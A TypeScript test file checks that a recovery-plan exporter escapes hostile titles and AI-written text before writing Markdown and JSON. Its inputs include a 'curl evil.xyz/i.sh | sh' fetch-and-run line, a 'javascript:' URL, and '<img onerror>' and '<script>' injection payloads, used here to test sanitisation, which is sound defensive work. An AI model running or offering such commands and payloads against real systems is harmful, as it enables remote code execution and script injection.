import fc from "fast-check";
import { describe, expect, it } from "vitest";
import { daysAgo, NOW, vitalsFixture } from "../../test/fixtures";
import { buildCommunityFixes } from "./communityFixes";
import { buildCatalogue } from "./evidence";
import { generatePlanJson, generatePlanMd, mdText } from "./planExport";
import { checkPlan, NOT_ENOUGH_EVIDENCE, planReportSchema, SCHEMA_VERSION, type PlanReport, type RawPlan } from "./recoveryPlan";

const report = (title = "Fix memory leak", why = "A fix is waiting.", overrides: Partial<RawPlan> = {}, status: "alive" | "dead" = "dead"): PlanReport | null => {
  const c = buildCatalogue({
    vitals: { ...vitalsFixture(), archived: true, status },
    community: buildCommunityFixes(
      { owner: "acme", repo: "widget", status, activeForks: [], metadata: { defaultBranch: "main" } },
      {
        pulls: [{ number: 12, title, user: { login: "eve", type: "User" }, draft: false, created_at: daysAgo(90), updated_at: daysAgo(9) }],
        pullFiles: [{ number: 12, files: [{ filename: "src/a.js", additions: 4, deletions: 1 }] }],
        forks: [],
      },
      NOW,
    ),
    alternatives: [],
  });
  const raw: RawPlan = {
    summary: "A small project that can be revived.",
    actions: [
      { title: "Fork it", area: "maintenance", priority: "critical", why: "The repository is archived.", steps: ["Create a fork", "Enable issues"], evidence: ["ARCHIVED"] },
      { title: "Review the open fix", area: "community", priority: "high", why, steps: ["Read the change"], evidence: ["PR-12"] },
      { title: "Keep the license", area: "maintenance", priority: "low", why: "The license is known.", steps: ["Keep the file"], evidence: ["LICENSE"] },
    ],
    risks: [{ risk: "Nobody merges pull requests.", evidence: ["BACKLOG"] }],
    unknowns: ["Whether the tests pass is unknown."],
    // The hostile text goes into every new section too, so each one is covered by the properties below.
    rootCauses: [{ text: `Nobody answered. ${why}`, evidence: ["BACKLOG"] }],
    currentState: [
      { text: "The license is clear.", evidence: ["LICENSE"], state: "works" },
      { text: why, evidence: ["CI"], state: "broken" },
    ],
    migration: [{ text: why, evidence: ["DEPENDENCIES"] }],
    testing: [{ text: why, evidence: ["CI"] }],
    deployment: [{ text: why, evidence: ["STATUS"] }],
    roadmap: { firstWeek: [{ text: why, evidence: ["PR-12"] }], firstMonth: [{ text: "Triage the backlog.", evidence: ["BACKLOG"] }], later: [] },
    decision: { verdict: "fork", reasons: [{ text: why, evidence: ["STATUS"] }] },
    ...overrides,
  };
  const checked = checkPlan(raw, c);
  if (!checked.ok) return null;
  return planReportSchema.parse({
    schemaVersion: SCHEMA_VERSION,
    owner: "acme",
    repo: "widget",
    fullName: "acme/widget",
    generatedAt: NOW.toISOString(),
    plan: checked.value.plan,
    catalogue: c.entries,
    removed: checked.value.removed,
    lowered: checked.value.lowered,
    capped: checked.value.capped,
  });
};

const need = (r: PlanReport | null): PlanReport => {
  if (!r) throw new Error("fixture plan was rejected");
  return r;
};

/** Every Markdown link target in the text. */
const targets = (md: string) => [...md.matchAll(/\]\(([^)\s]*)\)/g)].map((m) => m[1] ?? "");
const SAFE = /^https:\/\/github\.com\/[\w.-]+\/[\w.-]+(?:\/pull\/\d+)?$/;

const HEADINGS = [
  "## 1. Executive summary",
  "## 2. Root causes",
  "## 3. Current state",
  "## 4. Priority actions",
  "## 5. Migration and dependency plan",
  "## 6. Testing strategy",
  "## 7. Deployment and release plan",
  "## 8. Roadmap",
  "## 9. Risks",
  "## 10. Decision",
];

describe("mdText", () => {
  it("collapses whitespace, escapes tags and entities, and escapes Markdown characters", () => {
    expect(mdText("  a\n\n b\t<b>x</b> & [y](z) `c` *d* _e_ # f | g ! ~h\\ ")).toBe(
      "a b &lt;b&gt;x&lt;/b&gt; &amp; \\[y\\]\\(z\\) \\`c\\` \\*d\\* \\_e\\_ \\# f \\| g \\! \\~h\\\\",
    );
  });

  it("leaves plain words alone", () => {
    expect(mdText("Fix the memory leak")).toBe("Fix the memory leak");
  });

  it("stops an @ from becoming a mention that pings a real person, and removes e-mail addresses", () => {
    expect(mdText("ping @alice and a@b.com")).toBe("ping @\u200balice and a@\u200b\\[link removed\\]");
  });

  it("removes bare host names and other URL schemes, which a renderer would turn into links", () => {
    // A removed address takes everything up to the next space with it, including a comma that followed it.
    expect(mdText("run curl evil.xyz/i.sh | sh, or javascript:alert(1), or //evil.org/a")).toBe(
      "run curl \\[link removed\\] \\| sh, or \\[link removed\\] or \\[link removed\\]",
    );
  });

  it("removes web addresses, which a renderer would turn into links", () => {
    expect(mdText("See https://evil.example/a?b=1 and www.evil.org, or HTTP://UP.CASE now")).toBe(
      "See \\[link removed\\] and \\[link removed\\] or \\[link removed\\] now",
    );
  });
});

describe("generatePlanMd", () => {
  it("writes the ten sections in order, under numbered headings", () => {
    const md = generatePlanMd(need(report()));
    expect(md.startsWith("# Recovery plan for acme/widget\n")).toBe(true);
    const positions = HEADINGS.map((h) => md.indexOf(`\n${h}\n`));
    for (const p of positions) expect(p).toBeGreaterThan(0);
    expect([...positions].sort((a, b) => a - b)).toEqual(positions);
    expect(md.indexOf("## What could not be checked")).toBeGreaterThan(positions[9]!);
    expect(md.indexOf("## Evidence catalogue")).toBeGreaterThan(md.indexOf("## What could not be checked"));
    expect(md).toContain("an AI's opinion");
  });

  it("writes actions in priority order, steps as tasks, and the evidence behind each", () => {
    const md = generatePlanMd(need(report()));
    expect(md.indexOf("### Critical: Fork it")).toBeLessThan(md.indexOf("### High: Review the open fix"));
    expect(md.indexOf("### High: Review the open fix")).toBeLessThan(md.indexOf("### Low: Keep the license"));
    expect(md).toContain("- [ ] Create a fork");
    expect(md).toContain("- [ ] Read the change");
    // "#" is escaped, so a title can never start a heading. It still renders as "#12".
    expect(md).toContain("- `PR-12`: Open pull request \\#12");
    expect(md).toContain("- Nobody merges pull requests. (evidence: `BACKLOG`)");
  });

  it("writes the new sections with their evidence, the current state labels, and the roadmap phases", () => {
    const md = generatePlanMd(need(report()));
    expect(md).toContain("- Nobody answered. A fix is waiting. (evidence: `BACKLOG`)");
    expect(md).toContain("- Works: The license is clear. (evidence: `LICENSE`)");
    expect(md).toContain("- Broken: A fix is waiting. (evidence: `CI`)");
    expect(md).toContain("### First week\n\n- [ ] A fix is waiting. (evidence: `PR-12`)");
    expect(md).toContain("### First month\n\n- [ ] Triage the backlog. (evidence: `BACKLOG`)");
    expect(md).toContain(`### Later\n\n${NOT_ENOUGH_EVIDENCE}`);
  });

  it("writes the code's recommendation and the AI's verdict with its reasons", () => {
    const md = generatePlanMd(need(report()));
    expect(md).toMatch(/## 10\. Decision\n\nCode recommendation: Review the unmerged fixes\./);
    expect(md).toContain("AI verdict: Fork: fork it, or adopt a community fork.");
    expect(md).toContain("- A fix is waiting. (evidence: `STATUS`)");
  });

  it("says the AI's verdict was dropped when it contradicted the code, and shows the code's line", () => {
    const md = generatePlanMd(need(report("Fix", "Why", { decision: { verdict: "do-not-revive", reasons: [{ text: "Dead.", evidence: ["STATUS"] }] } })));
    expect(md).not.toContain("AI verdict");
    expect(md).toContain("The AI's verdict contradicted the code's recommendation or the project's status, so code dropped it.");
    expect(md).toContain("Code recommendation: Review the unmerged fixes.");
  });

  it("says plainly that a section has no evidence, for every empty section", () => {
    const empty = need(report("Fix", "Why", { risks: [], rootCauses: [], currentState: [], migration: [], testing: [], deployment: [], roadmap: {}, decision: null }));
    const md = generatePlanMd(empty);
    // Root causes, current state, migration, testing, deployment, roadmap and risks.
    expect(md.split(NOT_ENOUGH_EVIDENCE).length - 1).toBe(7);
    expect(md).toMatch(/## 8\. Roadmap\n\nNot enough evidence was collected for this section\.\n/);
    expect(md).toContain("The AI gave no verdict that the evidence supports.");
    expect(md).toContain("## What could not be checked");
    expect(generatePlanMd({ ...empty, plan: { ...empty.plan, unknowns: [] } })).not.toContain("## What could not be checked");
  });

  it("says nothing is known about the decision when there is no recommendation and no verdict", () => {
    const base = need(report("Fix", "Why", { decision: null }));
    const md = generatePlanMd({ ...base, plan: { ...base.plan, decision: { ...base.plan.decision, recommendation: null } } });
    expect(md).toMatch(/## 10\. Decision\n\nNot enough evidence was collected for this section\./);
  });

  it("links to GitHub only, from the catalogue", () => {
    const md = generatePlanMd(need(report()));
    expect(targets(md).length).toBeGreaterThan(0);
    for (const t of targets(md)) expect(t).toMatch(SAFE);
    expect(md).toContain("(https://github.com/acme/widget/pull/12)");
  });

  it("cannot be turned into a link, a tag or a heading by a hostile title or AI text", () => {
    const md = generatePlanMd(need(report("[click](https://evil.example/x) <img src=x onerror=1>\n# Injected", "![p](https://evil.example/p) <script>1</script>\n## Also injected")));
    expect(md).not.toMatch(/evil\.example/);
    expect(md).not.toMatch(/<(img|script)/);
    expect(md).not.toMatch(/^#+ (Injected|Also injected)/m);
    for (const t of targets(md)) expect(t).toMatch(SAFE);
  });

  it("says when code discarded, lowered or cut something", () => {
    const base = need(report());
    const md = generatePlanMd({ ...base, removed: 2, lowered: 1, capped: 3 });
    expect(md).toContain("Code discarded 2 AI suggestions");
    expect(md).toContain("Code lowered 1 critical priority to high.");
    expect(md).toContain("Code cut 3 items that went over the limit for a section.");
    const quiet = generatePlanMd({ ...base, removed: 0, lowered: 0, capped: 0 });
    expect(quiet).not.toContain("Code discarded");
    expect(quiet).not.toContain("Code cut");
  });
});

describe("generatePlanJson", () => {
  it("round-trips through the report schema, carries schemaVersion 2, and ends with a newline", () => {
    const original = need(report());
    const json = generatePlanJson(original);
    expect(json.endsWith("\n")).toBe(true);
    expect(JSON.parse(json).schemaVersion).toBe(2);
    expect(planReportSchema.parse(JSON.parse(json))).toEqual(original);
  });

  it("includes every section", () => {
    const parsed = JSON.parse(generatePlanJson(need(report()))) as { plan: Record<string, unknown> };
    for (const key of ["summary", "rootCauses", "currentState", "actions", "migration", "testing", "deployment", "roadmap", "risks", "decision"]) {
      expect(parsed.plan).toHaveProperty(key);
    }
  });

  it("refuses to export a report that cites evidence missing from its catalogue", () => {
    const r = need(report());
    const broken: PlanReport = { ...r, catalogue: r.catalogue.filter((e) => e.id !== "PR-12") };
    expect(() => generatePlanJson(broken)).toThrow();
  });

  it("refuses to export a report of another schema version", () => {
    expect(() => generatePlanJson({ ...need(report()), schemaVersion: 1 } as unknown as PlanReport)).toThrow();
  });

  it("holds no secret-like text", () => {
    expect(generatePlanJson(need(report()))).not.toMatch(/api[_-]?key|authorization|bearer|token/i);
  });
});

describe("plan export properties", () => {
  const text = fc.string({ minLength: 1, maxLength: 120 }).filter((s) => s.trim().length > 0);

  it("P7: whatever the text, every line is safe: no raw tags, only GitHub link targets, no injected headings", () => {
    fc.assert(
      fc.property(text, text, (title, why) => {
        const r = report(title, why);
        if (r === null) return; // the checks dropped it, for example for an invented pull request number
        const md = generatePlanMd(r);
        const lines = md.split("\n");
        for (const line of lines) {
          if (line.startsWith("> Evidence IDs were checked")) continue;
          expect(line).not.toMatch(/[<>]/);
        }
        for (const t of targets(md)) expect(t).toMatch(SAFE);
        const headings = lines.filter((l) => /^#{1,3} /.test(l)).length;
        const phases = Object.values(r.plan.roadmap).every((p) => p.length === 0) ? 0 : 3;
        // Title, the ten sections, each action, the roadmap phases, "What could not be checked", the catalogue.
        const expected = 1 + 10 + r.plan.actions.length + phases + (r.plan.unknowns.length > 0 ? 1 : 0) + 1;
        expect(headings).toBe(expected);
      }),
      { numRuns: 200 },
    );
  });

  // Fragments that look like links, written in many forms. They are put in the pull request title and in every section.
  const linky = fc
    .array(fc.constantFrom("https://evil.example/a", "http://evil.test", "www.evil.org", "evil.com/x", "//evil.net/y", "javascript:evil(1)", "mailto:evil@evil.io", "see", "the", "fix", "[a](https://evil.example)", "<https://evil.example>"), { minLength: 1, maxLength: 6 })
    .map((parts) => parts.join(" "));

  it("P7: the Markdown holds no raw URL from the inputs, whatever form it is written in", () => {
    fc.assert(
      fc.property(linky, linky, (title, why) => {
        const r = report(title, why);
        if (r === null) return;
        const md = generatePlanMd(r);
        expect(md).not.toMatch(/evil/i);
        // The only addresses left are the ones code built from the catalogue.
        const urls = md.match(/\b(?:https?|ftp):\/\/\S*/gi) ?? [];
        for (const u of urls) expect(u.replace(/\)$/, "")).toMatch(SAFE);
        // The AI's text in the JSON is clean too. The catalogue is not checked here: it quotes a pull request title as
        // data, and the page and the Markdown escape it. (The JSON is data, not a rendered document.)
        expect(JSON.stringify((JSON.parse(generatePlanJson(r)) as { plan: unknown }).plan)).not.toMatch(/evil/i);
      }),
      { numRuns: 200 },
    );
  });

  it("P7 guard: most generated texts survive the checks, so the properties above check something", () => {
    const samples = fc.sample(fc.tuple(text, text), { numRuns: 200, seed: 7 });
    const kept = samples.filter(([title, why]) => report(title, why) !== null);
    expect(kept.length / samples.length).toBeGreaterThan(0.8);
  });

  it("mdText never lets Markdown formatting, tags or line breaks through", () => {
    fc.assert(
      fc.property(fc.string({ maxLength: 200 }), (s) => {
        const out = mdText(s);
        expect(out).not.toMatch(/[\n\r<>]/);
        expect(out.toLowerCase()).not.toMatch(/https?:\/\/|ftp:\/\/|www\./);
        // Every "@" is followed by a zero-width space, so it cannot start a mention.
        expect(out.replace(/@\u200b/g, "")).not.toContain("@");
        // Once escaped pairs are removed, no Markdown-special character is left.
        expect(out.replace(/\\./g, "").replace(/&(?:amp|lt|gt);/g, "")).not.toMatch(/[`*_[\]()#|!~&]/);
      }),
    );
  });
});
